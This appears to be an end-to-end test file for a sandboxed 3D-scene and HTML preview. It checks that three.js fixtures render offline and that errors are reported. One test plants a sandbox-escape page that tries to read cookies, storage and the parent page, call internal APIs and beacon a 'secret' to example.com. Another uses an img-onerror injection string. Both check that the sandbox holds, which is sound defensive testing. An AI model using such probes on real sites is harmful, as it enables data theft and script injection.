"""Web pages and 3D scenes in the preview, without internet: every request to another host is refused in these tests.
The scenes are fixtures of the forms that models write; the real-model check is done by hand (docs/design.md, 4.5)."""
import io
import json
import re

from conftest import ROOT, SCENE
import pytest
from PIL import Image, ImageChops
from playwright.sync_api import expect

from test_regressions_e2e import generate, finished

pytestmark = pytest.mark.e2e

BODY = """const scene = new THREE.Scene(), camera = new THREE.PerspectiveCamera(60, innerWidth / innerHeight, .1, 100);
camera.position.z = 3;
const renderer = new THREE.WebGLRenderer();
renderer.setSize(innerWidth, innerHeight);
document.body.appendChild(renderer.domElement);
scene.add(new THREE.Mesh(new THREE.TorusKnotGeometry(.7, .2), new THREE.MeshNormalMaterial()));
"""
BLOOM = """const composer = new EffectComposer(renderer);
composer.addPass(new RenderPass(scene, camera));
composer.addPass(new UnrealBloomPass(new THREE.Vector2(256, 256), .3, .4, .85));
new OrbitControls(camera, renderer.domElement);
composer.render();
"""
MAP = """<script type="importmap">{"imports": {"three": "https://unpkg.com/three@0.169.0/build/three.module.js",
  "three/addons/": "https://unpkg.com/three@0.169.0/examples/jsm/"}}</script>"""
IMPORTS = """import * as THREE from 'three';
import { OrbitControls } from 'three/addons/controls/OrbitControls.js';
import { EffectComposer } from 'three/addons/postprocessing/EffectComposer.js';
import { RenderPass } from 'three/addons/postprocessing/RenderPass.js';
import { UnrealBloomPass } from 'three/addons/postprocessing/UnrealBloomPass.js';
"""
CDN = 'https://cdn.jsdelivr.net/npm/three@0.150.1/'
OLD = BODY.replace('TorusKnotGeometry', 'TorusKnotBufferGeometry') + 'renderer.outputEncoding = THREE.sRGBEncoding;\nnew THREE.OrbitControls(camera, renderer.domElement);\nrenderer.render(scene, camera);\n'
SCENES = {
    'classic r128 with OrbitControls': ('HTML preview', '<html><head><script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script>'
        '<script src="https://cdn.jsdelivr.net/npm/three@0.128.0/examples/js/controls/OrbitControls.js"></script></head><body><script>' + OLD + '</script></body></html>'),
    'classic, script tags forgotten': ('HTML preview', '<!doctype html><html><body><script>' + OLD + '</script></body></html>'),
    'modules with import map': ('HTML preview', f'<!doctype html><html><head>{MAP}</head><body><script type="module">{IMPORTS}{BODY}{BLOOM}</script></body></html>'),
    'modules, no head': ('HTML preview', f'{MAP}<script type="module">{IMPORTS}{BODY}{BLOOM}</script>'),
    'modules with full addresses': ('HTML preview', '<html><head></head><body><script type="module">' + IMPORTS.replace("'three'", f'"{CDN}build/three.module.js"').replace("'three/addons/", f"'{CDN}examples/jsm/") + BODY + BLOOM + '</script></body></html>'),
    'JavaScript only, classic': ('3D scene', OLD),
    'JavaScript only, module': ('3D scene', IMPORTS + BODY + BLOOM),
}


@pytest.fixture
def offline(page, arena):
    refused = []

    def route(r):
        if r.request.url.startswith((arena.url, 'data:', 'blob:', 'file:')):
            return r.continue_()
        refused.append(r.request.url)
        r.abort()

    page.context.route('**/*', route)
    return refused


def show(page, title, source):
    page.evaluate('([source, title]) => openArtifact(source, title, panes[0])', [source, title])


def picture(locator):
    return Image.open(io.BytesIO(locator.screenshot())).convert('RGB')


def colours(image):
    return len(set(image.resize((80, 80)).get_flattened_data()))


def seen(locator, seconds=12):
    """The number of colours once something is drawn."""
    for _ in range(seconds * 2):
        found = colours(picture(locator))
        if found > 30:
            return found
        locator.page.wait_for_timeout(500)
    return found


@pytest.mark.critical
@pytest.mark.parametrize('name', SCENES)
def test_scene_is_drawn_without_internet(page, offline, name):
    title, source = SCENES[name]
    show(page, title, source)
    expect(page.locator('#mTitle')).to_have_text('3D scene')
    assert seen(page.locator('#mFrame')) > 30
    expect(page.locator('#previewStatus')).to_have_text('Running')
    expect(page.locator('#previewError')).to_be_hidden()
    assert not offline


@pytest.mark.critical
@pytest.mark.parametrize('name', SCENES)
def test_downloaded_scene_opens_alone_from_disk(page, offline, tmp_path, name):
    title, source = SCENES[name]
    show(page, title, source)
    page.locator('#mMore').click()
    with page.expect_download() as event:
        page.locator('#mDl').click()
    assert event.value.suggested_filename == 'tqarena-scene.html'
    path = tmp_path / 'scene.html'
    event.value.save_as(path)
    assert '127.0.0.1' not in path.read_text()
    alone = page.context.new_page()
    problems = []
    alone.on('pageerror', lambda error: problems.append(str(error)))
    alone.goto(path.as_uri())
    assert seen(alone.locator('body')) > 30
    assert not problems and not offline
    alone.close()


def test_answer_opens_by_itself_moves_and_can_be_repaired(page, offline, engine):
    page.set_viewport_size({'width': 1440, 'height': 900})
    generate(page, 'BROKEN SCENE please'); finished(page)
    expect(page.locator('#modal')).to_have_class(re.compile(r'\bopen\b'))  # nobody pressed Run scene
    problem = page.locator('#previewError')
    expect(problem).to_contain_text('The scene has an error.')
    expect(problem).to_contain_text(re.compile('BAD|Script error'))
    page.get_by_role('button', name='Ask the model to fix it').click(); finished(page)
    asked = page.locator('.msg.user').last
    expect(asked).to_contain_text('The preview of your 3D scene shows this problem')
    assert engine.requests[-1]['body']['messages'][-1]['content'].endswith('Nothing else can be loaded.')
    expect(problem).to_be_hidden()
    expect(page.locator('#previewStatus')).to_have_text('Running')
    frame = page.locator('#mFrame')
    assert seen(frame) > 30
    first = picture(frame); page.wait_for_timeout(700)
    assert ImageChops.difference(first, picture(frame)).getbbox()  # it turns
    page.locator('#mRevision').select_option(index=0)
    expect(problem).to_contain_text('The scene has an error.')


def test_long_code_is_folded_and_old_answers_stay_closed(page, offline):
    generate(page, 'SCENE please'); finished(page)
    card = page.locator('.code-card')
    expect(card.locator('b').first).to_have_text('3D scene')
    expect(card.locator('pre')).to_be_hidden()
    card.get_by_text(re.compile(r'^Code, \d+ lines$')).click()
    expect(card.locator('pre')).to_contain_text('THREE.WebGLRenderer')
    page.reload()
    expect(page.locator('.code-card')).to_be_visible()
    expect(page.locator('#modal')).to_be_hidden()
    page.locator('.code-card').get_by_role('button', name='Run scene').click()
    expect(page.locator('#modal')).to_be_visible()
    page.keyboard.press('Escape')
    page.locator('#mClose').press('Escape')
    expect(page.locator('#modal')).to_be_hidden()


def test_previews_can_be_kept_from_opening(page, offline):
    page.goto(page.url.split('?')[0] + '?view=settings&section=chat')
    page.get_by_role('switch', name='Open previews by themselves').click()
    page.locator('#workspaceChat').click()
    generate(page, 'SCENE please'); finished(page)
    expect(page.locator('.code-card')).to_be_visible()
    expect(page.locator('#modal')).to_be_hidden()
    page.reload()
    page.goto(page.url.split('?')[0] + '?view=settings&section=chat')
    expect(page.get_by_role('switch', name='Open previews by themselves')).not_to_be_checked()


def test_phone_runs_a_scene_on_the_whole_screen(page, offline):
    page.set_viewport_size({'width': 390, 'height': 844})
    generate(page, 'BROKEN SCENE please'); finished(page)
    expect(page.locator('#modal')).to_be_hidden()
    page.get_by_role('button', name='Run scene').click()
    box = page.locator('#modal').bounding_box()
    assert box['x'] == 0 and box['width'] == 390
    page.get_by_role('button', name='Ask the model to fix it').click()
    expect(page.locator('#modal')).to_be_visible()  # the repaired scene comes to the front
    expect(page.locator('#previewError')).to_be_hidden()
    assert seen(page.locator('#mFrame')) > 30
    assert page.evaluate('document.documentElement.scrollWidth <= innerWidth')


def test_three_reports_a_mistake_only_in_the_console(page, offline):
    show(page, '3D scene', OLD + 'scene.add({});')
    expect(page.locator('#previewError')).to_contain_text('object not an instance of THREE.Object3D')
    expect(page.locator('#previewStatus')).to_have_text('Running with an error')


def test_error_names_the_line_of_the_code(page, offline, browser):
    show(page, 'HTML preview', SCENES['modules with import map'][1].replace('composer.render();', '\n\nnothingHere();'))
    source = page.locator('#mCode').input_value()
    line = source[:source.index('nothingHere')].count('\n') + 1
    if browser.browser_type.name != 'webkit':  # WebKit may hide details of a script in a sandbox
        expect(page.locator('#previewError')).to_contain_text(f'(line {line})')


def test_empty_picture_is_said(page, offline):
    show(page, '3D scene', OLD.replace('camera.position.z = 3', 'camera.position.z = -300'))
    expect(page.locator('#previewError')).to_contain_text('there is nothing to see', timeout=15000)
    expect(page.locator('#previewFix')).to_be_visible()


def test_missing_library_and_missing_file_are_named(page, offline):
    show(page, 'HTML preview', '<html><head><script src="https://cdn.example.com/cannon.min.js"></script></head><body>x</body></html>')
    problem = page.locator('#previewError')
    expect(problem).to_contain_text('asks for cannon.min.js from cdn.example.com')
    assert not offline  # not even asked for
    page.locator('#previewAllow').click()
    expect(problem).to_contain_text('asks for cannon.min.js')
    assert 'https://cdn.example.com/cannon.min.js' in offline  # the user allowed it, this test refused it
    show(page, 'HTML preview', '<html><body><script src="game.js"></script></body></html>')
    expect(problem).to_contain_text('A file is missing: game.js.')
    show(page, 'HTML preview', SCENES['modules with import map'][1].replace("import * as THREE", "import { FBXLoader } from 'three/addons/loaders/FBXLoader.js';\nimport * as THREE"))
    expect(problem).to_contain_text('FBXLoader.js')


@pytest.mark.critical
def test_no_webgl_is_said_in_words(page, offline):
    # Before every script of the page and of the preview, like a browser that has no WebGL.
    page.add_init_script("""const get = HTMLCanvasElement.prototype.getContext;
      HTMLCanvasElement.prototype.getContext = function (type, ...rest) { return /webgl/.test(type) ? null : get.call(this, type, ...rest); };""")
    page.reload()
    page.locator('.pane').first.wait_for()
    show(page, '3D scene', OLD)
    problem = page.locator('#previewError')
    expect(problem).to_contain_text('This browser cannot draw 3D here.')
    expect(problem).to_contain_text('Download the scene and open it in another browser.')
    expect(problem.get_by_role('button', name='Download')).to_be_visible()
    expect(page.locator('#previewStatus')).to_have_text('Cannot draw here')


@pytest.mark.critical
def test_preview_cannot_reach_the_page_the_api_or_the_network(page, offline, arena, engine):
    attack = """<!doctype html><html><body><pre id="out"></pre><script>
const out = {};
const attempt = async (name, run) => { try { out[name] = String(await run()); } catch (error) { out[name] = 'refused'; } };
(async () => {
  await attempt('parent', () => parent.document.title);
  await attempt('cookie', () => document.cookie);
  await attempt('storage', () => localStorage.length);
  await attempt('api', () => fetch('ARENA/api/config').then(r => r.status));
  await attempt('engine', () => fetch('ENGINE/models').then(r => r.status));
  await attempt('image', () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = 'https://example.com/x.png?secret'; }));
  await attempt('frame', () => { const f = document.createElement('iframe'); f.src = 'https://example.com/'; document.body.append(f); return new Promise((yes, no) => setTimeout(no, 400)); });
  await attempt('top', () => { top.location = 'https://example.com/'; return new Promise((yes, no) => setTimeout(no, 400)); });
  document.getElementById('out').textContent = JSON.stringify(out);
})();
</script></body></html>""".replace('ARENA', arena.url).replace('ENGINE', engine.url)
    show(page, 'HTML preview', attack)
    out = page.frame_locator('#mFrame').locator('#out')
    expect(out).to_contain_text('top')
    result = json.loads(out.inner_text())
    assert result.pop('cookie') in ('refused', '')  # WebKit gives an empty list instead of an error
    assert set(result.values()) == {'refused'}
    assert not offline and all(r['authorization'] for r in engine.model_requests)  # only tqArena itself asked, with the key
    assert page.locator('#mFrame').get_attribute('sandbox') == 'allow-scripts allow-pointer-lock allow-modals'
    assert page.url.startswith(arena.url)


def test_messages_of_the_page_are_shown_as_text(page, offline):
    show(page, 'HTML preview', '<html><body><script>console.error("<img src=x onerror=document.title=1>")</script></body></html>')
    expect(page.locator('#previewError')).to_contain_text('<img src=x')
    assert page.locator('#previewError img').count() == 0


def test_open_in_a_new_tab_and_full_screen(page, offline):
    show(page, *SCENES['modules with import map'])
    seen(page.locator('#mFrame'))
    page.locator('#mMore').click()
    with page.context.expect_page() as event:
        page.locator('#mTab').click()
    tab = event.value
    assert seen(tab.locator('body')) > 30
    assert tab.locator('iframe').get_attribute('sandbox') == 'allow-scripts allow-pointer-lock allow-modals'
    tab.close()
    if page.locator('#mFull').is_visible():
        page.locator('#mFull').click()
        page.wait_for_function('document.fullscreenElement?.id === "mFrame"')
        page.evaluate('document.exitFullscreen()')


def test_compared_windows_show_scenes_and_errors(page, offline):
    page.evaluate('() => { panes.push(newPane()); renderGrid(); }')
    page.set_viewport_size({'width': 1440, 'height': 900})
    generate(page, 'BROKEN SCENE please')
    expect(page.locator('.pv-t .status')).to_have_count(2, timeout=20000)
    assert seen(page.locator('.pv-stage').first) > 30


def test_version_in_words_matches_the_shipped_files():
    version = json.loads((ROOT / 'static/vendor/three/manifest.json').read_text())['version']
    assert f'VERSION = "{version}"' in (ROOT / 'static/ui/scene.js').read_text()
    assert 'three.min.js' in SCENE
